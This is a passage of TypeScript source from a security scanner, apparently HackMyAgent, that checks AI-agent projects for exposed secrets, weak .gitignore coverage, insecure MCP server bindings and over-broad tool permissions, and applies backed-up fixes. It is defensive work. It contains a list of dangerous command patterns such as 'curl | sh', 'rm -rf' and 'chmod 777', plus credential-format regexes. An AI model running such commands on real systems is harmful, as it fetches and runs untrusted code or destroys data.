    const filePath = await this.resolveFixWriteTarget(requestedPath, checkIds);
    if (filePath === null) return false;

    // #314 — never rewrite a backup archive, HMA's own or a previous run's.
    // #300/#304 gate RECOVERABILITY: they guarantee a copy exists before a
    // write. They do not stop `--fix` from redacting the archive the user
    // RESTORES from, and once #309 stopped excluding archives from detection
    // this became reachable for every prior run's backup. Refusing is
    // fail-safe, so this may key on the directory name.
    //
    // #317 — the name test is anchored on `ctx.targetDir`, so it answers "is
    // this an archive inside the scanned tree". The run's OWN backup is also
    // asked about by identity, because the two are not the same question: the
    // name test needs `filePath` and `targetDir` to be spelled compatibly, and
    // trusting that they are is how the last four rounds started.
    //
    // #341 — the archive half no longer walks the path's SEGMENTS looking for a
    // name. It asks whether the file is inside the backup directory this tree
    // uses, decided by identity. That covers a previous run's backup, this run's
    // own, and every respelling of either, and it stops recognising directories
    // that merely carry the name — which is what left a
    // `vendor/.hackmyagent-backup/lib/…` credential in plaintext.
    const ctx = this.backupContext;
    const ownBackup = ctx ? await this.isInsideOwnBackup(filePath) : 'no';
    const inArchive = ctx ? await this.isInsideArchiveBase(filePath, ctx.targetDir) : 'no';
    // #341, second-order — a write that lands inside ANOTHER tree's backup is
    // allowed (this run has already made a recoverable copy), but it degrades
    // that tree's own rollback: `rollback <child>` will restore the redaction
    // over the redaction and report success. The bytes are recoverable only
    // through `rollback <this target>`, and nothing said so — the disclosure
    // lived in a changelog sentence, which is not a place a user looks.
    //
    // Decided by IDENTITY, not by a name. It gates no decision, so the cost of
    // recognising one directory too many is a sentence of advice, while the cost
    // of recognising one too few is a silent false "Rollback complete" in a tree
    // the user thinks they can recover — and an exact-name test got BOTH wrong,
    // firing on a vendored directory carrying the name and missing a real
    // nested base spelled `.HACKMYAGENT-BACKUP` on a case-insensitive disk.
    if (ctx && inArchive === 'no' && await this.resolvesToANestedArchive(filePath, ctx.targetDir)) {
      this.fixWritesIntoForeignArchive.push(filePath);
    }
    if (ownBackup === 'yes' || inArchive === 'yes') {
      this.fixWriteFailures.push({
        file: filePath,
        code: 'BACKUP-ARCHIVE',
        message: 'not written: this is a backup archive, and rewriting it would '
          + 'destroy the copy rollback restores from',
      });
      return false;
    }
    // #333 — an identity probe that FAILED is not a "no". The write gate is the
    // one caller for which "not our backup" authorises the write, so an
    // ancestor the filesystem would not describe has to stop it, with its own
    // cause rather than under a claim about a backup archive nobody established.
    if (ownBackup === 'unknown' || inArchive === 'unknown') {
      this.fixWriteFailures.push({
        file: filePath,
        code: 'BACKUP-IDENTITY-UNKNOWN',
        message: 'not written: a directory above this path could not be examined, so '
          + 'HackMyAgent cannot rule out that this is its own backup',
      });
      return false;
    }
    // #300 — a write the backup cannot undo is not a fix, it is data loss.
    // Reported through the same channel as a filesystem refusal, because to
    // the user it is the same outcome: the issue is still there and the fix
    // did not land.
    if (!(await this.ensureBackupCovers(filePath))) {
      this.fixWriteFailures.push({
        file: filePath,
        code: 'BACKUP-UNCOVERED',
        message: 'not written: no recoverable backup copy could be made for this path',
      });
      return false;
    }
    try {
      await fs.writeFile(filePath, content);
      // Recorded regardless of whether any finding names this path, so
      // `recordCreatedFiles` can decide what was GENERATED without relying
      // on finding attribution.
      this.fixWritePaths.push(filePath);
      return true;
    } catch (err) {
      // Recorded, not swallowed. Returning a bare `false` made these sites
      // quieter than the gateway path they were modelled on: the user saw an
      // ordinary unfixed finding whose remedy was `secure --fix` — the
      // command that had just silently failed — with no way to tell "never
      // attempted" from "attempted and the filesystem refused". `scan()`
      // turns this list into one FIX-WRITE-FAILED finding.
      const e = err as NodeJS.ErrnoException;
      this.fixWriteFailures.push({
        file: filePath,
        code: e?.code || (err instanceof Error ? err.name : 'UnknownError'),
        message: err instanceof Error ? err.message : String(err),
      });
      return false;
    }
  }

  private async checkFilePermissions(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Files that should have restricted permissions
    const sensitiveFiles = [
      'secrets.json',
      '.env',
      '.env.local',
      'credentials.json',
      'auth.json',
    ];

    const permissionIssues: string[] = [];
    let perm001Unread = false;

    for (const filename of sensitiveFiles) {
      const filePath = path.join(targetDir, filename);
      try {
        const stats = await fs.stat(filePath);
        const mode = stats.mode & 0o777;

        // Check if world-readable (others have read permission)
        if (mode & 0o004) {
          permissionIssues.push(filename);

          if (autoFix) {
            // Routed through the failure recorder like every other mutation.
            // A thrown chmod (immutable flag, restrictive policy) was swallowed
            // by the enclosing `catch`, so the finding still reported
            // `fixed: true` with "Changed permissions to 600" on a file that
            // was still world-readable, and nothing anywhere said the write
            // had failed.
            //
            // #270 — contained like every other mutation. `chmod` follows
            // symlinks, so `secrets.json -> ~/.ssh/id_rsa` in a scanned repo
            // re-moded a file outside the tree. This is the same class as the
            // fix writes and it is not reached through `applyFixWrite`, so the
            // sweep has to name it explicitly rather than assume the chokepoint
            // covers everything that mutates the filesystem.
            //
            // #1039 — and recoverable like every other mutation: the mode it had
            // is recorded before it changes. A file this run copied already
            // carries it; any other gets a mode-only entry, not a copy.
            const modePath = await this.resolveFixWriteTarget(filePath, ['PERM-001']);
            if (modePath !== null && !(await this.ensureModeRecorded(modePath))) {
              this.fixWriteFailures.push({
                file: filePath,
                code: 'BACKUP-UNCOVERED',
                message: 'not changed: its mode could not be recorded in the backup, so rollback could not undo this',
              });
            } else if (modePath !== null) {
              try {
                await fs.chmod(modePath, 0o600);
              } catch (err) {
                const e = err as NodeJS.ErrnoException;
                this.fixWriteFailures.push({
                  file: filePath,
                  code: e?.code || (err instanceof Error ? err.name : 'UnknownError'),
                  message: err instanceof Error ? err.message : String(err),
                });
              }
            }
          }
        }
      } catch (err) {
        // #458 — a not-there errno is a completed measurement: the hazard is
        // absent. Any other errno is a probe the check could not complete;
        // `stat` failures are not ledgered by tracked-fs, so the check records
        // the path for SCAN-UNREAD-001 itself and withholds its verdict below
        // unless a hazard was measured on another file.
        const code = (err as NodeJS.ErrnoException).code ?? '';
        if (countsAsUnread(code)) {
          this.coverage.noteReadFailure(filePath, code);
          perm001Unread = true;
        }
      }
    }

    const passed = permissionIssues.length === 0;
    if (permissionIssues.length > 0 || !perm001Unread) {
      findings.push({
        checkId: 'PERM-001',
        name: 'Sensitive File Permissions',
        description: 'Sensitive files have overly permissive permissions',
        category: 'permissions',
        severity: 'high',
        passed,
        message: passed
          ? 'All sensitive files have appropriate permissions'
          : `Files with overly permissive permissions: ${permissionIssues.join(', ')}`,
        // `file` makes the failing finding survive the user-facing
        // concrete-findings filter (#250).
        file: passed ? undefined : permissionIssues[0],
        fixable: true,
        fixed: autoFix && !passed,
        fix: passed ? undefined : `${this.cliName} secure --fix`,
        // Cited instead of `fix` when the chmod above was swallowed (immutable
        // flag, read-only mount, restrictive MAC policy) and verification
        // proved the file is still world-readable. Names only the files that
        // are still failing, because the re-scan recomputes this list.
        manualFix: passed ? undefined : chmodFix(permissionIssues),
        fixMessage: autoFix && !passed ? 'Changed permissions to 600' : undefined,
        details: passed ? undefined : { files: permissionIssues },
        guidance: 'Overly broad file permissions let any user on the system read sensitive config files that may contain credentials or API keys.',
      });
    }

    return findings;
  }

  private async checkGitSecurity(
    targetDir: string,
    autoFix: boolean,
    ignorePaths: string[] = [],
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Existence-aware severity (#250): a missing or incomplete .gitignore
    // is a LOW hardening advisory on its own; it becomes a HIGH exposure
    // only when a file matching an uncovered pattern actually exists.
    // `walkBounded` means the walk could not prove absence because a BOUND
    // stopped it (a deep or huge tree), so we must not downgrade to LOW on
    // an empty result — that would recreate the silent-miss the adversarial
    // review caught. A directory the walk could not LIST is not a bound: it is
    // an unread input on the coverage ledger, disclosed by SCAN-UNREAD-001 at
    // the exit-2 floor, and escalating a git finding on it as well would let
    // a severity derived from an obstruction decide the exit code (#588).
    const { keyFiles, namedSensitive, bounded: walkBounded } =
      await this.collectSensitiveArtifacts(targetDir);
    const unlistedDirs = this.coverage.unreadableInputs.directories > 0;

    // GIT-001: Check for missing .gitignore
    const gitignorePath = path.join(targetDir, '.gitignore');
    let gitignoreExists = false;
    let gitignoreContent = '';

    try {
      gitignoreContent = await fs.readFile(gitignorePath, 'utf-8');
      gitignoreExists = true;
    } catch {}

    // Default .gitignore content.
    //
    // #389 — it names the backup directory. This file is only ever written by
    // a `--fix` run, and a `--fix` run only writes once its backup exists, so
    // the run that generates it has always just put the pre-fix copy of every
    // credential it redacted under `.hackmyagent-backup/<stamp>/`. Without the
    // entry, `git add -A` after `--fix` committed the plaintext the fix had
    // removed from the live file.
    const defaultGitignore = `# Secrets and credentials
.env
.env.*
secrets.json
credentials.json
*.pem
*.key

# HackMyAgent --fix backups (pre-fix copies, including any credential a fix removed)
${BACKUP_DIR_NAME}/

# IDE
.idea/
.vscode/

# Dependencies
node_modules/

# Build
dist/
`;

    let git001Fixed = false;
    if (!gitignoreExists && autoFix) {
      git001Fixed = await this.applyFixWrite(gitignorePath, defaultGitignore, ['GIT-001']);
      if (git001Fixed) {
        gitignoreContent = defaultGitignore;
        gitignoreExists = true;
      }
    }

    // Only report if .gitignore is missing.
    // Severity is existence-aware (#250): LOW as a pure hardening
    // advisory, HIGH when sensitive files are actually present with
    // nothing ignoring them. Un-ignored .env exposure stays owned by
    // GIT-003 (content-calibrated), so it does not escalate GIT-001.
    if (!gitignoreExists || git001Fixed) {
      const presentSensitive = [...keyFiles, ...namedSensitive];
      // HIGH when a sensitive file is actually present, OR when the walk
      // could not prove absence (fail-safe): a missing .gitignore over an
      // unverifiable tree is treated as exposure, not hygiene advice.
      const git001Exposed = presentSensitive.length > 0 || walkBounded;
      const git001Named = presentSensitive.slice(0, 3).join(', ');
      findings.push({
        checkId: 'GIT-001',
        name: 'Missing .gitignore',
        description: presentSensitive.length > 0
          ? `No .gitignore and sensitive files present: ${git001Named}${presentSensitive.length > 3 ? ` (+${presentSensitive.length - 3} more)` : ''}`
          : git001Exposed
            ? 'No .gitignore and the project tree could not be fully scanned for sensitive files'
            : unlistedDirs
              ? 'No .gitignore file to prevent accidental commits (a directory could not be listed — see SCAN-UNREAD-001)'
              : 'No .gitignore file to prevent accidental commits',
        category: 'git',
        severity: git001Exposed ? 'high' : 'low',
        passed: git001Fixed,
        message: 'Create .gitignore to protect sensitive files',
        file: '.gitignore',
        fixable: true,
        fixed: git001Fixed,
        fix: `${this.cliName} secure --fix`,
        details: presentSensitive.length > 0 ? { files: presentSensitive } : undefined,
        guidance: presentSensitive.length > 0
          ? `Sensitive files (${git001Named}) exist in this project with no .gitignore — a single git add . commits them. Create a .gitignore now; if any were already committed, rotate them and run git rm --cached on each.`
          : git001Exposed
            ? 'This project has no .gitignore and its tree is too large or deep to fully verify no keys or secrets files are present. Add a .gitignore covering .env, secrets.json, *.pem, *.key and confirm no such files are tracked.'
            : unlistedDirs
              ? 'Without .gitignore, sensitive files (.env, secrets.json, *.pem, *.key) can be accidentally committed to version control and exposed. A directory in this tree could not be listed, so what it holds is unknown — the SCAN-UNREAD-001 finding names it and carries the remedy.'
              : 'Without .gitignore, sensitive files (.env, secrets.json, *.pem, *.key) can be accidentally committed to version control and exposed.',
      });
    }

    // GIT-002: Check for missing sensitive patterns in .gitignore
    // Only check if .gitignore exists — GIT-001 handles creation
    if (gitignoreExists) {
      const sensitivePatterns = ['.env', 'secrets.json', '*.pem', '*.key'];
      const missingPatterns: string[] = [];

      // Line-aware presence check (#250): a comment or substring mention
      // of a pattern no longer counts as covering it.
      for (const pattern of sensitivePatterns) {
        if (!this.gitignorePatternCovered(pattern, gitignoreContent)) {
          missingPatterns.push(pattern);
        }
      }

      let git002Fixed = false;
      if (missingPatterns.length > 0 && autoFix) {
        const patternsToAdd = '\n# Security patterns (auto-added)\n' + missingPatterns.join('\n') + '\n';
        const git002Content = gitignoreContent + patternsToAdd;
        git002Fixed = await this.applyFixWrite(gitignorePath, git002Content, ['GIT-002']);
        if (git002Fixed) gitignoreContent = git002Content;
      }

      // Exposure is computed authoritatively (git check-ignore) over ALL
      // present sensitive files — NOT gated on the textual missingPatterns
      // list — so a file that a catch-all `*` "covers" textually but a
      // negation re-includes is still caught (#250 adversarial reviews).
      // Un-ignored .env exposure stays owned by GIT-003, so .env-basename
      // files are excluded here.
      const presentSensitive = [
        ...keyFiles,
        ...namedSensitive.filter((f) => {
          const b = path.basename(f);
          return b === 'secrets.json' || b === 'credentials.json';
        }),
      ];
      const committableFiles = await this.committableSensitiveFiles(
        targetDir,
        presentSensitive,
        gitignoreContent,
      );
      // GIT-002 speaks for the committable files it names, so its severity
      // is computed from the ones in scope. A file an `.hmaignore` scope rule
      // excludes (whole-path, or `<path>:GIT-002`) is reported on a record of
      // its own, which the scope pass moves to `outOfScope`. Folding both into
      // one record kept it in `findings` at HIGH: `file` is the in-scope
      // `.gitignore`, so the path rule only re-pointed it, and `.gitignore`
      // took the excluded files' place in `details.files`. Each probe names
      // one committable file, so a `.gitignore:GIT-002` rule never scopes one
      // out.
      const scopeRules = this.currentRun.hmaIgnore
        ?? { present: false, file: '.hmaignore', rules: [], errors: [] };
      const outOfScopeFiles = committableFiles.filter((p) => {
        const m = matchHmaIgnore({ checkId: 'GIT-002', file: p }, scopeRules, ignorePaths);
        return !!m && isScopeChannel(m.channel);
      });
      const exposedFiles = committableFiles.filter((p) => !outOfScopeFiles.includes(p));
      if (outOfScopeFiles.length > 0) {
        findings.push({
          checkId: 'GIT-002',
          name: 'Incomplete .gitignore',
          description: `Committable sensitive files present: ${outOfScopeFiles.slice(0, 3).join(', ')}${outOfScopeFiles.length > 3 ? ` (+${outOfScopeFiles.length - 3} more)` : ''}`,
          category: 'git',
          severity: 'high',
          passed: false,
          message: 'Ignore or remove the committable sensitive files',
          file: outOfScopeFiles[0],
          fixable: false,
          details: { files: outOfScopeFiles },
          guidance: `These sensitive files are not git-ignored and would be committed by a single git add . (${outOfScopeFiles.slice(0, 3).join(', ')}). Ignore them; if any was already committed, rotate its contents and run git rm --cached on it.`,
        });
      }

      // Fire when the gitignore is missing hygiene patterns OR a present
      // sensitive file is actually committable.
      if (missingPatterns.length > 0 || exposedFiles.length > 0) {
        // Escalate to HIGH when a committable file is present, OR when the
        // walk could not prove absence for a key/secrets pattern (fail-safe).
        const nonEnvMissing = missingPatterns.some((p) => p !== '.env');
        const git002Exposed = exposedFiles.length > 0;
        const git002Unverifiable = !git002Exposed && walkBounded && nonEnvMissing;
        const git002High = git002Exposed || git002Unverifiable;
        const missingLabel = missingPatterns.length > 0 ? missingPatterns.join(', ') : '(patterns present)';

        findings.push({
          checkId: 'GIT-002',
          name: 'Incomplete .gitignore',
          description: git002Exposed
            ? `Committable sensitive files present: ${exposedFiles.slice(0, 3).join(', ')}${exposedFiles.length > 3 ? ` (+${exposedFiles.length - 3} more)` : ''}`
            : git002Unverifiable
              ? `Missing: ${missingLabel} (project tree could not be fully scanned to confirm no matching files exist)`
              : unlistedDirs
                ? `Missing: ${missingLabel} (no committable matching files found; a directory could not be listed — see SCAN-UNREAD-001)`
                : `Missing: ${missingLabel} (no committable matching files found)`,
          category: 'git',
          severity: git002High ? 'high' : 'low',
          passed: git002Fixed,
          message: missingPatterns.length > 0 ? `Add patterns: ${missingPatterns.join(', ')}` : 'Ignore or remove the committable sensitive files',
          file: '.gitignore',
          fixable: true,
          fixed: git002Fixed,
          fix: `${this.cliName} secure --fix`,
          details: git002Exposed ? { files: exposedFiles } : undefined,
          guidance: git002Exposed
            ? `These sensitive files are not git-ignored and would be committed by a single git add . (${exposedFiles.slice(0, 3).join(', ')}). Ignore them; if any was already committed, rotate its contents and run git rm --cached on it.`
            : git002Unverifiable
              ? `The .gitignore is missing ${missingLabel} and the project tree is too large or deep to confirm no matching key or secrets files exist. Add the patterns and verify no such files are tracked.`
              : unlistedDirs
                ? `No committable files match the missing patterns among what could be listed, but a directory in this tree could not be — the SCAN-UNREAD-001 finding names it. Adding the patterns now (${missingLabel}) means a future key or secrets file is never committed by accident.`
                : `No committable files match the missing patterns yet, but adding them now (${missingLabel}) means a future key or secrets file is never committed by accident.`,
        });
      }
    }

    // GIT-003: Check if .env exists but not in .gitignore
    let envExists = false;
    try {
      await fs.access(path.join(targetDir, '.env'));
      envExists = true;
    } catch {}

    // Re-read gitignore in case we modified it
    try {
      gitignoreContent = await fs.readFile(gitignorePath, 'utf-8');
    } catch {}

    // Authoritative committability (#250 adversarial reviews): a comment,
    // substring mention, root-anchored/dir-only rule, or a `.env.*`-only
    // rule no longer wrongly counts as ignoring `.env`. git check-ignore
    // decides in a git repo; the heuristic backstops non-git targets.
    const envAtRisk =
      envExists && (await this.committableSensitiveFiles(targetDir, ['.env'], gitignoreContent)).length > 0;

    let git003Fixed = false;
    if (envAtRisk && autoFix) {
      const git003Content = gitignoreContent + '\n.env\n';
      git003Fixed = await this.applyFixWrite(gitignorePath, git003Content, ['GIT-003']);
      if (git003Fixed) gitignoreContent = git003Content;
    }

    // Only report if .env is at risk
    if (envAtRisk) {
      // GIT-003 severity is calibrated by content, not mere presence (#242).
      // An un-ignored `.env` that actually holds a secret is real exposure
      // (CRITICAL — floors the downstream opena2a composite); a secret-less
      // `.env` (config-only, e.g. PORT=3000) is preventive hygiene (HIGH).
      // The guidance is conditional too — we don't claim "contains API keys"
      // when the file demonstrably does not.
      let envContent = '';
      try {
        envContent = await fs.readFile(path.join(targetDir, '.env'), 'utf-8');
      } catch {}
      const hasSecrets = envBodyContainsSecrets(envContent);

      findings.push({
        checkId: 'GIT-003',
        name: '.env Not Ignored',
        description: hasSecrets
          ? '.env contains secret-like values but is not in .gitignore - credentials may be committed'
          : '.env exists but not in .gitignore - secrets added later may be committed',
        category: 'git',
        severity: hasSecrets ? 'critical' : 'high',
        passed: git003Fixed,
        message: 'Add .env to .gitignore',
        file: '.env',
        fixable: true,
        fixed: git003Fixed,
        fix: `${this.cliName} secure --fix`,
        guidance: hasSecrets
          ? '.env contains API keys or secrets. Without .gitignore protection, a single git add . can expose all credentials in your repository history.'
          : 'No secrets detected in this .env yet, but .env files are where credentials accumulate. Add .env to .gitignore now so a future key is never committed by accident.',
      });
    }

    return findings;
  }

  private async checkNetworkSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    // #637 — every root spelling is read and evaluated on its own; each
    // record names the file it came from and a fix writes back to it.
    const rootMcp = await readRootMcpConfigs(targetDir);

    for (const cfg of rootMcp.configs) {
      let mcpConfig: Record<string, unknown> | null = null;
      try {
        mcpConfig = JSON.parse(cfg.content);
      } catch {}

      // NET-001: Check for servers bound to 0.0.0.0
      let boundToAllInterfaces = false;
      for (const [, server] of mcpServerEntries(mcpConfig)) {
        if (!server || typeof server !== 'object') continue;
        if (serverArgs(server).some((arg) => arg.includes('0.0.0.0'))) {
          boundToAllInterfaces = true;
          break;
        }
      }

      let net001Fixed = false;
      if (boundToAllInterfaces && autoFix) {
        // Replace 0.0.0.0 with 127.0.0.1 in the file
        const fixedContent = cfg.content.replace(/0\.0\.0\.0/g, '127.0.0.1');
        net001Fixed = await this.applyFixWrite(cfg.path, fixedContent, ['NET-001']);
      }

      // Only report if bound to 0.0.0.0
      if (boundToAllInterfaces) {
        findings.push({
          checkId: 'NET-001',
          name: 'Server Bound to All Interfaces',
          description: 'Server bound to 0.0.0.0 - accessible from any network',
          category: 'network',
          severity: 'critical',
          passed: net001Fixed,
          message: 'Change 0.0.0.0 to 127.0.0.1',
          file: cfg.name,
          fixable: true,
          fixed: net001Fixed,
          fix: `${this.cliName} secure --fix`,
          guidance: 'Binding to 0.0.0.0 exposes the server to the entire network. Use 127.0.0.1 for local-only access. If remote access is needed, use a reverse proxy with authentication.',
        });
      }

      // NET-002: Check for remote MCP servers without TLS
      let hasInsecureRemote = false;
      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        // A `url` that is not a string (`7`, an object) is no address.
        const server = entry as { url?: unknown };
        if (typeof server.url === 'string' && server.url.startsWith('http://')) {
          hasInsecureRemote = true;
          break;
        }
      }

      // Only report if insecure remote found
      if (hasInsecureRemote) {
        findings.push({
          checkId: 'NET-002',
          name: 'Remote MCP Without TLS',
          description: 'Remote server using HTTP instead of HTTPS',
          category: 'network',
          severity: 'high',
          passed: false,
          message: 'Change http:// to https://',
          file: cfg.name,
          fixable: false,
          fix: `Update URL to https:// in ${cfg.name}`,
          guidance: 'HTTP traffic is unencrypted and vulnerable to man-in-the-middle attacks. An attacker on the network can intercept and modify MCP server communications.',
        });
      }
    }

    return findings;
  }

  private async checkMcpAdvanced(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Credential patterns with their env var names for auto-fix (stricter patterns to reduce false positives)
    const credPatterns = [
      { name: 'ANTHROPIC_API_KEY', pattern: /sk-ant-api\d{2}-[a-zA-Z0-9_-]{20,}/, envVar: 'ANTHROPIC_API_KEY' },
      { name: 'OPENAI_API_KEY', pattern: /sk-proj-[a-zA-Z0-9]{20,}/, envVar: 'OPENAI_API_KEY' },
      { name: 'OPENAI_API_KEY', pattern: /sk-[a-zA-Z0-9]{48,}/, envVar: 'OPENAI_API_KEY' },
      { name: 'GITHUB_TOKEN', pattern: /ghp_[a-zA-Z0-9]{36}/, envVar: 'GITHUB_TOKEN' },
      { name: 'GITHUB_TOKEN', pattern: /github_pat_[a-zA-Z0-9]{22}_[a-zA-Z0-9]{59}/, envVar: 'GITHUB_TOKEN' },
      { name: 'GOOGLE_API_KEY', pattern: /AIza[0-9A-Za-z_-]{35}/, envVar: 'GOOGLE_API_KEY' },
      { name: 'STRIPE_KEY', pattern: /sk_live_[0-9a-zA-Z]{24,}/, envVar: 'STRIPE_SECRET_KEY' },
      { name: 'SLACK_TOKEN', pattern: /xox[baprs]-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24}/, envVar: 'SLACK_TOKEN' },
      { name: 'SENDGRID_KEY', pattern: /SG\.[a-zA-Z0-9_-]{22}\.[a-zA-Z0-9_-]{43}/, envVar: 'SENDGRID_API_KEY' },
    ];

    // #637 — every root spelling is read and evaluated on its own; each
    // record names the file it came from and a fix writes back to it.
    const rootMcp = await readRootMcpConfigs(targetDir);

    for (const cfg of rootMcp.configs) {
      let mcpConfig: Record<string, unknown> | null = null;
      try {
        mcpConfig = JSON.parse(cfg.content);
      } catch {}

      // MCP-003: Check for secrets in env vars
      let hasHardcodedSecrets = false;
      let mcp003Fixed = false;

      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        const server = entry as { env?: Record<string, string> };
        if (server.env) {
          for (const [key, value] of Object.entries(server.env)) {
            // Check if value is a hardcoded secret (not a reference).
            // #281 — the guard was `!value.includes('${')`, looser even than
            // CRED-001's: ANY value containing `${` anywhere was exempt, so
            // `"sk-ant-api03-<live> ${X}"` passed clean. Now each candidate
            // match is tested for whether it sits outside a well-formed
            // reference.
            if (typeof value === 'string') {
              for (const { pattern, envVar } of credPatterns) {
                if (hasCredentialOutsideEnvRef(value, pattern)) {
                  hasHardcodedSecrets = true;

                  if (autoFix) {
                    // Replace with env var reference
                    server.env[key] = '${' + envVar + '}';
                    mcp003Fixed = true;
                  }
                  break;
                }
              }
            }
          }
        }
      }

      // Save fixed config
      if (mcp003Fixed) {
        mcp003Fixed = await this.applyFixWrite(cfg.path, JSON.stringify(mcpConfig, null, 2), ['MCP-003']);
      }

      // Only report if hardcoded secrets found
      if (hasHardcodedSecrets) {
        findings.push({
          checkId: 'MCP-003',
          name: 'Hardcoded Secrets in MCP',
          description: 'Secrets found in MCP env vars',
          category: 'mcp',
          severity: 'critical',
          passed: mcp003Fixed,
          message: 'Use ${ENV_VAR} references instead',
          file: cfg.name,
          fixable: true,
          fixed: mcp003Fixed,
          fix: `${this.cliName} secure --fix`,
          guidance: `Hardcoded API keys in ${cfg.name} are exposed to anyone with repo access. Run opena2a protect . to encrypt them into a secure vault — keys are injected at runtime, never stored as plaintext.`,
        });
      }

      // MCP-004: Check for default credentials
      const defaultPasswords = ['postgres', 'password', 'admin', 'root', '123456', 'default'];
      let hasDefaultCreds = false;
      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        const server = entry as { args?: string[] };
        if (Array.isArray(server.args)) {
          const argsStr = serverArgs(server).join(' ').toLowerCase();
          for (const pwd of defaultPasswords) {
            if (argsStr.includes(`password`) && argsStr.includes(pwd)) {
              hasDefaultCreds = true;
              break;
            }
          }
        }
      }

      // Only report if default credentials found
      if (hasDefaultCreds) {
        findings.push({
          checkId: 'MCP-004',
          name: 'Default Credentials',
          description: 'MCP server using default password',
          category: 'mcp',
          severity: 'critical',
          passed: false,
          message: 'Change to strong unique password',
          file: cfg.name,
          fixable: false,
          fix: 'openssl rand -base64 24',
          guidance: `Default passwords (postgres, admin, root, etc.) are the first thing attackers try. Generate a strong random password and update ${cfg.name}.`,
        });
      }

      // MCP-005: Check for wildcard tool access
      let hasWildcardTools = false;
      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        // A list or a string is searched for `*`; any other parsed value
        // (`{}`, a number) holds no `*` and must not throw on `.includes`.
        const tools = (entry as { allowedTools?: unknown }).allowedTools;
        if ((Array.isArray(tools) || typeof tools === 'string') && tools.includes('*')) {
          hasWildcardTools = true;
          break;
        }
      }

      // Only report if wildcard tools found
      if (hasWildcardTools) {
        findings.push({
          checkId: 'MCP-005',
          name: 'Wildcard Tool Access',
          description: 'Server allows all tools (*)',
          category: 'mcp',
          severity: 'high',
          passed: false,
          message: 'Restrict to specific tools needed',
          file: cfg.name,
          fixable: false,
          fix: 'Replace "*" with specific tool names in allowedTools (e.g., ["read_file", "list_directory"])',
          guidance: 'Wildcard tool access gives the AI unrestricted capabilities. Limit to only the tools your workflow actually needs to reduce attack surface.',
        });
      }
    }

    return findings;
  }

  private async checkClaudeAdvanced(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const claudeSettingsPath = path.join(targetDir, '.claude', 'settings.json');

    // `.claude/settings.json`, parsed the way `detect` parses it (#363).
    //
    // Two ways this used to disagree with `detect` on the same file, both
    // leaving `secure` — the CI gate — as the one that missed: bare
    // `JSON.parse` choked on the `//` comments and trailing commas that Claude
    // Code itself accepts, and a prose allow entry was invisible without the
    // callback `detect` passes.
    //
    // ONE file, deliberately. A loop that also read `settings.local.json` and
    // reassigned this variable was tried and reverted: `CLAUDE-003` reads the
    // same variable, so adding a gitignored `settings.local.json` SILENCED a
    // CRITICAL `sudo` + `rm -rf` finding on `settings.json` and downgraded the
    // verdict. Covering a second file has to give each file its own read, not
    // share one slot between two checks; it is filed as its own issue rather
    // than bolted on here.
    let claudeSettings: unknown = null;
    let claudeSettingsText = '';
    try {
      const content = await fs.readFile(claudeSettingsPath, 'utf-8');
      const parsed = parseAiConfig(content, 'settings.json');
      if (parsed !== undefined) {
        claudeSettings = parsed;
        claudeSettingsText = content;
      }
    } catch {}

    // CLAUDE-002: Check for overly permissive allowed commands
    //
    // #363 — this used to be `perm.includes('(*)') || perm === 'Bash(*)' || …`,
    // which misses every documented wildcard spelling but one: `Bash(*:*)` does
    // not contain the substring `(*)`, and neither do `mcp__*`, `Read(//**)`,
    // `WebFetch(domain:*)`, a bare tool name, or `defaultMode:
    // "bypassPermissions"`, which turns permissions off wholesale. `secure` is
    // the CI gate, so the command most users run was the one that missed this
    // while `detect` reported HIGH on the same file.
    //
    // It now shares ONE vocabulary with `detect` (#364,
    // `src/scanner/permission-vocabulary.ts`) so the next spelling is added
    // once and the two commands cannot disagree in direction again. The walk
    // reads permission KEYS and never descends into `deny` — a deny list is
    // supposed to be full of wildcards, and reading one as a grant is how the
    // remediation ends up telling the reader to delete `Read(*.key)`.
    const overlyPermissive = claudeSettings ? walkConfigForGrants(claudeSettings, proseAllowEntry) : undefined;

    // Only report if overly permissive
    if (overlyPermissive) {
      // #379 — the line of the judged value, found by following the walk's own
      // path through the raw JSON (`lineOfJsonValue`), the same citation
      // `detect` makes for this file. Never a text search: a deny entry holds
      // the same text. Without a line this HIGH rendered no `Verify:` at all.
      const grantLine = overlyPermissive.at
        ? lineOfJsonValue(claudeSettingsText, overlyPermissive.at.path, overlyPermissive.at.value)
        : undefined;
      findings.push({
        checkId: 'CLAUDE-002',
        name: 'Overly Permissive Permissions',
        // `entry` is raw by contract (the line locator matches it against the
        // file), so it is escaped HERE, at the point it becomes report text.
        // `reason` and `fix` arrive escaped from the vocabulary.
        // Redacted AND capped, not merely escaped. A permission entry can carry
        // a credential — `Bash(* -H "x-api-key: sk-…")` is a legal allow entry —
        // and this description lands in CI logs. It was previously the one
        // surface that skipped `redactLikelySecrets` entirely.
        description: `Settings allow unrestricted tool access: "${forFinding(overlyPermissive.entry)}" ${forFinding(overlyPermissive.reason)}`,
        category: 'claude-code',
        severity: 'high',
        passed: false,
        message: 'Scope permissions to specific paths',
        file: path.join('.claude', 'settings.json'),
        ...(grantLine !== undefined ? { line: grantLine } : {}),
        fixable: false,
        fix: forFinding(overlyPermissive.fix),
        guidance: 'Wildcard permissions give the AI unrestricted shell, read, or write access. Scope each permission to the specific commands and paths your workflow needs. Entries in the deny list are restrictions and are never reported here.',
      });
    }

    // CLAUDE-003: Check for dangerous Bash patterns
    let hasDangerousBash = false;
    const dangerousPatterns = ['rm -rf', 'rm -r', 'chmod 777', 'curl | sh', 'wget | sh', 'sudo'];
    // `permissions.allow` only. `deny` carries these same strings by design —
